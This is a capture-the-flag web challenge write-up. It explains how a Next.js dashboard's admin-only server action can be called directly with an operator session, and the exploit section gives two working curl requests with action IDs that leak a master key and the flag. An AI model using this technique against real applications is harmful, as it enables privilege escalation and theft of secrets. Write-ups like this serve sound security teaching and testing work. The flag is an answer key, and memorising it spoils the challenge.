# Need to Know

**Category:** Web · **Points:** 250

Northfall Ops is the name of the app in this challenge.

## Challenge Overview

A fleet-operations dashboard at `https://16.178.198.97:8445/` — a Next.js App Router app. The login form posts a Server Action; the dashboard renders an "Admin Tools" panel only for admins.

## Initial Insight

Broken access control / client-side-only authorization. The "Admin Tools" panel (which calls `rotateMasterKey`) is rendered only when `role === "admin"` **in the client**, but the server action itself performs **no** role check — so any logged-in operator can invoke it directly.

## Approach

1. Log in with the pre-filled demo creds (`ops_demo` / `FleetOps2026!`) to get an operator session cookie (`mf_session=ops_demo:operator`).
2. Read the dashboard client chunk to recover the server-action IDs it registers via `createServerReference`.
3. Call the admin-only `rotateMasterKey` action directly with the operator cookie.

## Exploit

The dashboard chunk `_next/static/chunks/app/dashboard/page-072a1462d7823250.js` registers six server actions, including `607f7769…` = `rotateMasterKey` → `{status, masterKey}`.

1. Login action to get the operator cookie:

   ```
   curl -sk -c cj.txt "$U/" \
     -H "Next-Action: a5b8c1700254906b8b9f3e720dd2717f4fdb6f17" \
     -F '1_username=ops_demo' -F '1_password=FleetOps2026!' \
     -F '0=["$K1",["username","password"]]'
   ```

2. Call the admin action as operator:

   ```
   curl -sk -b cj.txt "$U/dashboard" \
     -H "Next-Action: 607f7769e56d192f55e330682d03024a29b94c9d" \
     -H "Content-Type: text/plain;charset=UTF-8" --data '[]'
   ```

   → `{"status":"rotated","masterKey":"bypass{f1c7d2bb1aa2a930fc7bf031}"}`

## Decryption Script

No separate script was written; the two requests above are the whole exploit.

## Result

The server action trusts a client-side role gate, so an operator calls `rotateMasterKey` and receives the master key.

## Flag

`bypass{f1c7d2bb1aa2a930fc7bf031}`  (submit as `BYPASS_CTF{f1c7d2bb1aa2a930fc7bf031}`)
